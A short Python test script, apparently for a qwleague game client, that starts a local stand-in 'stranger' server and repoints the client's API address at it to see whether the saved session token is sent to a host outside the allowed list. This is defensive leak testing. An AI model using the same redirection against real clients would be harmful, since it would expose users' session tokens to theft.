"""evil2.py <port> <restart|other|same>: restart: the address moved to a host outside the list and the menu loaded again; other: a kept session of another site's; same: one of this site's. What each address was sent"""
import sys; from match import *; from http.server import BaseHTTPRequestHandler, HTTPServer
W = sys.argv[2]; tok = re.search(r'qwl_session=([^ ;\s]+)', (Q/'run/session.txt').read_text())[1]; got = []
class H(BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_POST(self): b = self.rfile.read(int(self.headers.get('Content-Length') or 0)); got.append((self.path, tok.encode() in b)); r = b'{"ok":true,"code":200,"data":{"queue":{"status":"idle"},"session":null}}'; self.send_response(200); self.send_header('Content-Length', str(len(r))); self.end_headers(); self.wfile.write(r)
P2 = 9900 + int(PORT) % 100; h = HTTPServer(('127.0.0.2', P2), H); threading.Thread(target=h.serve_forever, daemon=True).start()
c = Client(f'e2{W}', API); c.wait(4)
if W == 'restart':
    print('saved:', c.tok.read_text().split('\n')[1:], '| address', c.g('api_base')); c.cmd(f'set qwl_api http://127.0.0.2:{P2}'); c.cmd('menu_restart'); c.wait(8); print('after a reload: address', c.g('api_base'), '| requests to the stranger:', len(got), got[:3])
else:
    c.cmd('disconnect'); t = c.tok.read_text().split('\n')[0]; c.tok.write_text(t + '\n' + ('https://qwleague.com' if W == 'other' else API) + '\n'); n = len(log() if 'log' in globals() else []); c.cmd('menu_restart'); c.wait(6)
    print(W, 'address', c.g('api_base'), 'signed in as', c.g('me_name'), 'screen', c.g('scr'), 'token left in the menu:', c.g('api_token') not in ("''", '', None))
print(c.errors()); c.close(); h.shutdown()
